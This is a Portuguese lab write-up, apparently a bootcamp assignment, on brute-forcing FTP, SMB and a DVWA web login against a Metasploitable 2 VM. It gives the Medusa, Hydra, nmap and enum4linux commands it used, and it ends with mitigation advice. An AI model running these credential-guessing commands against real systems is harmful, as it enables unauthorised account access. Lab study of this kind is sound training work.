# 🔐 Desafio de Projeto - Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 🎯 Objetivo
Documentar os estudos e testes realizados em ambiente controlado sobre ataques de força bruta e medidas de prevenção, como parte do **Bootcamp Santander Cibersegurança: do Zero à Prática** da [DIO](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica).

> ⚠️ **Aviso:** Todos os testes descritos foram realizados exclusivamente em ambiente de laboratório isolado para fins educacionais.

---

## 🖥️ Ambiente de Laboratório

- **Virtualizador:** VirtualBox
- **Tipo de Rede:** Host-Only (rede interna isolada)
- **Rede:** `[ex: 192.168.56.0/24]`

| Máquina (VM) | Função | Sistema Operacional | Endereço IP | Observações |
| :--- | :--- | :--- | :--- | :--- |
| **Kali Linux** | Máquina Atacante | Kali Linux | `[ex: 192.168.56.102]` | Ferramentas Medusa e Hydra instaladas |
| **Metasploitable 2** | Máquina Alvo | Ubuntu (vulnerável) | `[ex: 192.168.56.101]` | Serviços FTP, SMB e DVWA |

*(Opcional: adicione aqui um print da configuração de rede ou do `ifconfig`/`ip a`)*
`![Configuração do Ambiente](images/ambiente.png)`


Testar conectividade com o alvo (`ping.PNG`):
```bash
ping -c 3 192.168.56.101
```

---

## 🧪 Cenários Estudados

### 1. Serviço FTP
- **O que é:** *(explique brevemente o que é o protocolo FTP e por que senhas fracas são um risco)*
O FTP (File Transfer Protocol) é um protocolo de transferência de arquivos que não possui criptografia. O uso de senhas fracas em conjunto com o FTP é uma combinação muito vulnerável à ataques de força bruta e dicionário.

- **O que foi observado:** *(descreva o que você testou/aprendeu na aula)*
Para este ataque Primeiro verifiquei portas abertas e as versões dos serviços para 

- **Evidência:** `![Teste FTP](images/ftp.png)`


Verificar portas abertas e versões dos serviços (`verificando portas abertas.PNG`):
```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

Criar wordlists para FTP (`Criando wordlists de usuários e senhas.PNG`):
```bash
echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt
echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```

Ataque de força bruta no FTP com Medusa (`encontrando senhas.PNG`):
```bash
medusa -h 192.168.56.101 -U usuários.txt -P senhas.txt -M ftp -t 10
```

Conectar via FTP (`conexão ftp.PNG` / `Acesso ftp bem sucedido.PNG`):
```bash
ftp 192.168.56.101
```

## Formulário Web (DVWA)

**O que é:** O DVWA (*Damn Vulnerable Web Application*) é uma aplicação web em PHP/MySQL feita com o objetivo de testar vulnerabilidades. A autenticação em formulários web funciona enviando os dados (usuário e senha) via requisição HTTP `POST` para o servidor validar.

**O que foi observado:** Para esse ataque, reutilizei wordlists anteriormente criadas para o ataque de força bruta no FTP. Escolhi a ferramenta **Hydra** para automatizar as tentativas de login no formulário do DVWA, testando automaticamente várias combinações de usuários e senhas até encontrar uma válida (`admin` / `password`).

**Evidência:**  
![Teste DVWA](images/dvwa.png)

### Wordlists
```bash
echo -e "admin\nmsfadmin\nmaria\njoao\nroot" > usuários.txt
echo -e "123456\npassword\nmsfadmin\nadmin" > senhas.txt
```

### Automação de tentativas de login em formulário web (DVWA) com Hydra
```bash
hydra -L usuários.txt -P senhas.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

### 3. Serviço SMB
- **O que é:** *(explique brevemente o que é o SMB e o conceito de password spraying)*
- **O que foi observado:** *(descreva o que você testou/aprendeu)*
- **Evidência:** `![Teste SMB](images/smb.png)`

Enumerar usuários e salvar saída (`enumeração de usuários.PNG`):
```bash
enum4linux -a 192.168.56.101 | tee enum_users.txt
```

Visualizar arquivo de enumeração (`Visualizando arquivo criado com a saída da enumeração.PNG`):
```bash
less enum_users.txt
```

Criar wordlists para SMB (`Criando wordlists smb.PNG`):
```bash
echo -e "user\nroot\nbackup\nmsfadmin\ngames\nsshd\nsyslog" > smb_usuários.txt
echo -e "123456\npassword\nadmin\nWelcome123\nmsfadmin" > smb_senhas.txt
```

Ataque de força bruta no SMB com Medusa (`encontrando senhas smb.PNG`):
```bash
medusa -h 192.168.56.101 -U smb_usuários.txt -P smb_senhas.txt -M smbnt -t 2 -T 50
```

Listar compartilhamentos SMB com as credenciais encontradas (`Acesso smb bem sucedido.PNG`):
```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Medidas de Mitigação e Prevenção
- Uso de senhas fortes e políticas de complexidade.
- Limitação de tentativas de login (*rate limiting*) e bloqueio temporário de conta.
- Autenticação multifator (MFA).
- Desativar serviços ou portas que não estejam em uso.

---

## 📚 Aprendizados e Referências
- *(Liste aqui o que você aprendeu de mais importante neste desafio)*
- [Bootcamp Santander Cibersegurança: do Zero à Prática (DIO)](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica)
- [Documentação do Kali Linux](https://www.kali.org/)
- [DVWA](http://www.dvwa.co.uk/)
